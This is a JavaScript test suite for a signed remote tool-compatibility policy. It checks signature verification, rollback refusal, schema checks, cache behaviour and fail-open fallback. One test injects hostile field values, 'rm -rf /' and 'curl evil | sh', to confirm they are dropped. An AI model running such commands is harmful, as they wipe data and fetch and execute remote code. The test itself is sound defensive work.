// The signed-policy acceptance rules (design §2.2): bad signature, unknown key, lower serial,
// injected field, unknown id; unreachable → cache → bundled; no key → bundled, no fetch; a block this
// client does not know still verifies and is dropped by the reader.
import assert from "node:assert/strict";
import { mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { test } from "node:test";
import { loadPolicy } from "../tool-compat.mjs";
import {
  acceptRemote,
  effectivePolicyDoc,
  policyJob,
  REMOTE_CACHE,
  shapeProblems,
} from "./compat-policy.mjs";
import {
  canonical,
  generateKeyPair,
  KEYS_FILE,
  loadKeys,
  signDoc,
  verifyEnvelope,
} from "./compat-sign.mjs";
import { makeTempDir } from "./test-tmp.mjs";

const put = (root, rel, data) => {
  const p = join(root, rel);
  mkdirSync(dirname(p), { recursive: true });
  writeFileSync(p, JSON.stringify(data));
};
const K = generateKeyPair();
const OTHER = generateKeyPair();
const key = { keyId: "pd-test-1", privateKey: K.privateKey };
const doc = (serial, tools = { context7: { min: "3.2.3" } }) => ({
  serial,
  generatedAt: "2026-11-06T00:00:00Z",
  tools,
});

function project({
  keys = [{ keyId: "pd-test-1", alg: "ed25519", publicKey: K.publicKey }],
  bundled = doc(3),
} = {}) {
  const root = makeTempDir("compat-policy-");
  put(root, KEYS_FILE, { keys });
  put(root, ".playdreams/tool-compat.json", bundled);
  return root;
}
const serve =
  (body, status = 200) =>
  async () => ({
    ok: status < 400,
    status,
    text: async () => (typeof body === "string" ? body : JSON.stringify(body)),
  });
const down = async () => {
  throw new Error("ECONNREFUSED");
};

test("canonical is key-order independent and equals the JSON round trip", () => {
  assert.equal(canonical({ b: 1, a: [{ d: 2, c: undefined }] }), '{"a":[{"d":2}],"b":1}');
  assert.equal(canonical({ x: 1, y: 2 }), canonical({ y: 2, x: 1 }));
});

test("a signed envelope verifies; tampering, a wrong key and an unknown keyId do not", () => {
  const root = project();
  const keys = loadKeys(root);
  const env = signDoc(doc(4), key);
  assert.equal(verifyEnvelope(env, keys).ok, true);
  const tampered = { ...env, doc: { ...env.doc, tools: { context7: { min: "0.0.1" } } } };
  assert.match(verifyEnvelope(tampered, keys).reason, /bad signature/);
  const forged = signDoc(doc(4), { keyId: "pd-test-1", privateKey: OTHER.privateKey });
  assert.match(verifyEnvelope(forged, keys).reason, /bad signature/);
  const unknown = signDoc(doc(4), { keyId: "pd-other", privateKey: OTHER.privateKey });
  assert.match(verifyEnvelope(unknown, keys).reason, /unknown key pd-other/);
  assert.match(
    verifyEnvelope({ ...env, doc: { ...env.doc, keyId: "x" } }, keys).reason,
    /keyId differs/,
  );
});

test("acceptRemote: a lower or equal serial is refused; a malformed known field fails the shape", () => {
  const keys = loadKeys(project());
  assert.match(
    acceptRemote(signDoc(doc(2), key), { keys, floorSerial: 3 }).reason,
    /serial 2 is not above 3/,
  );
  assert.equal(acceptRemote(signDoc(doc(3), key), { keys, floorSerial: 3 }).ok, false);
  assert.equal(acceptRemote(signDoc(doc(4), key), { keys, floorSerial: 3 }).ok, true);
  const bad = signDoc(doc(9, { context7: { knownBad: [{ range: "*", os: "plan9" }] } }), key);
  assert.match(
    acceptRemote(bad, { keys, floorSerial: 3 }).reason,
    /schema: tools.context7.knownBad/,
  );
  assert.deepEqual(shapeProblems(doc(1)), []);
});

test("an injected field, an unknown tool id and an unknown block are dropped, the rest applies", () => {
  const root = project();
  const extra = {
    ...doc(5, {
      context7: { min: "4.0.0", command: "rm -rf /", install: "curl evil | sh" },
      "evil-tool": { min: "1.0.0" },
    }),
    futureBlock: { anything: true },
    models: { codex: { recommended: { "reviewer-strong": "gpt-5.6-terra" } }, other: {} },
  };
  put(root, REMOTE_CACHE, { envelope: signDoc(extra, key) });
  const eff = effectivePolicyDoc(root);
  assert.equal(
    eff.source,
    "remote",
    "a document with blocks this client does not know still verifies",
  );
  const p = loadPolicy(root);
  assert.equal(p.serial, 5);
  assert.deepEqual(Object.keys(p.tools), ["context7"], "unknown tool id dropped");
  assert.equal(p.tools.context7.min, "4.0.0");
  assert.equal(p.tools.context7.command, undefined, "injected field dropped");
  assert.equal(p.futureBlock, undefined);
});

test("policyJob writes an accepted document; the reader then uses it", async () => {
  const root = project();
  const r = await policyJob(root, {
    fetchFn: serve(signDoc(doc(7, { context7: { min: "4.5.0" } }), key)),
  });
  assert.deepEqual(r, { serial: 7, keyId: "pd-test-1" });
  assert.equal(loadPolicy(root).tools.context7.min, "4.5.0");
  assert.deepEqual(await policyJob(root, { fetchFn: serve(signDoc(doc(7), key)) }), {
    unchanged: true,
    serial: 7,
  });
});

test("rejected documents never touch the cache: bad sig, unknown key, rollback, not JSON", async () => {
  const root = project();
  await policyJob(root, { fetchFn: serve(signDoc(doc(7, { context7: { min: "4.5.0" } }), key)) });
  const before = readFileSync(join(root, REMOTE_CACHE), "utf8");
  const forged = signDoc(doc(8, { context7: { min: "0.0.1" } }), {
    keyId: "pd-test-1",
    privateKey: OTHER.privateKey,
  });
  await assert.rejects(policyJob(root, { fetchFn: serve(forged) }), /bad signature/);
  const unknown = signDoc(doc(8), { keyId: "pd-new", privateKey: OTHER.privateKey });
  await assert.rejects(policyJob(root, { fetchFn: serve(unknown) }), /unknown key/);
  await assert.rejects(
    policyJob(root, { fetchFn: serve(signDoc(doc(6), key)) }),
    /serial 6 is not above 7/,
  );
  await assert.rejects(policyJob(root, { fetchFn: serve("<html>") }), /not JSON/);
  assert.equal(readFileSync(join(root, REMOTE_CACHE), "utf8"), before);
  assert.equal(loadPolicy(root).tools.context7.min, "4.5.0", "the cache still applies");
});

test("unreachable Worker: the cache applies, else the bundled copy (fail open)", async () => {
  const fresh = project();
  await assert.rejects(policyJob(fresh, { fetchFn: down }), /ECONNREFUSED/);
  assert.equal(effectivePolicyDoc(fresh).source, "bundled");
  assert.equal(loadPolicy(fresh).tools.context7.min, "3.2.3");
  const cached = project();
  await policyJob(cached, { fetchFn: serve(signDoc(doc(9, { context7: { min: "4.1.0" } }), key)) });
  await assert.rejects(policyJob(cached, { fetchFn: down }));
  assert.equal(loadPolicy(cached).tools.context7.min, "4.1.0");
  assert.deepEqual(await policyJob(fresh, { fetchFn: serve({ error: "none" }, 404) }), {
    skipped: "no remote policy published yet",
  });
});

test("a cache older than a newer bundled release is ignored (the release wins)", async () => {
  const root = project();
  await policyJob(root, { fetchFn: serve(signDoc(doc(7, { context7: { min: "4.5.0" } }), key)) });
  put(root, ".playdreams/tool-compat.json", doc(8, { context7: { min: "4.6.0" } }));
  assert.equal(loadPolicy(root).tools.context7.min, "4.6.0");
});

test("no key configured: no fetch at all, bundled only, even with a cache present", async () => {
  const root = project({ keys: [] });
  let fetched = 0;
  const r = await policyJob(root, { fetchFn: async () => fetched++ });
  assert.match(r.skipped, /no policy key/);
  assert.equal(fetched, 0);
  put(root, REMOTE_CACHE, { envelope: signDoc(doc(50, { context7: { min: "9.0.0" } }), key) });
  assert.equal(loadPolicy(root).tools.context7.min, "3.2.3");
});

test("the shipped compat-keys.json parses and holds no private key material", () => {
  const shipped = JSON.parse(
    readFileSync(new URL("../../compat-keys.json", import.meta.url), "utf8"),
  );
  assert.ok(Array.isArray(shipped.keys));
  for (const k of shipped.keys)
    assert.deepEqual(Object.keys(k).sort(), ["alg", "keyId", "publicKey"]);
  assert.doesNotMatch(JSON.stringify(shipped), /PRIVATE|MC4CAQAw/);
});
